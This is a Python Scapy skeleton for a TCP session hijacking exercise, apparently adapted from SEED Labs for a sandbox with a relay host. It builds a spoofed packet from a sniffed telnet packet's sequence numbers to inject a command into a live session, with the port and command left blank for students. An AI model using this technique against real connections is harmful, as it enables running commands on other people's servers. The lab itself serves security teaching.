#!/usr/bin/env python3
"""
TCP Session Hijacking - Scapy skeleton (SEED Labs Task 4/5, adapted).
Unlike the RST attack, you inject data WITHOUT resetting the connection,
so the session stays alive and the injected command actually runs.
Fill in every @@@@ yourself.
"""
import socket
from scapy.all import IP, TCP, raw

TELNET_PORT = @@@@          # the telnet port you found with nmap

SERVER_IP  = "10.1.26.9"
RELAY_PORT = 7879

# remote_sniff(): this sandbox's network never delivers a copy of the
# client<->server traffic to attacker (no port mirroring is configured
# for this sandbox), so attacker can't sniff that connection directly no
# matter which of its own interfaces it listens on. The server sees its
# own traffic perfectly normally though, so it sniffs locally on our
# behalf and sends the matching packet back to us over a plain UDP
# request/response.
def remote_sniff(port, timeout=30):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.settimeout(timeout)
    sock.sendto(f"SNIFF:{port}".encode(), (SERVER_IP, RELAY_PORT))
    data, _ = sock.recvfrom(65535)
    if data == b"TIMEOUT":
        raise RuntimeError(f"no packet seen on port {port} within {timeout}s - is there live traffic on it?")
    return IP(data)

# inject(): same reasoning as the RST attack skeleton. This sandbox's
# virtual network silently drops any packet whose source isn't this
# machine's own real address, so the final send has to happen on
# whichever host you're impersonating (found straight from the packet's
# own spoofed source field). The relay already running there does that
# for you - you still build the entire injected packet yourself.
def inject(pkt):
    relay_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    relay_sock.sendto(raw(pkt), (pkt[IP].src, RELAY_PORT))

print(f"Asking the server to sniff one in-flight packet on port {TELNET_PORT}...")
pkt = remote_sniff(TELNET_PORT)

ip = IP(src=pkt[IP].src, dst=pkt[IP].dst)   # same direction as the client
tcp = TCP(
    sport=pkt[TCP].sport,
    dport=pkt[TCP].dport,
    flags="PA",
    seq=pkt[TCP].seq + len(bytes(pkt[TCP].payload)),
    ack=pkt[TCP].ack,
)
data = "@@@@\r"   # the exact command you want the server to execute

inject(ip / tcp / data)
print("Injected. Confirm over SSH whether the command actually ran on the server.")
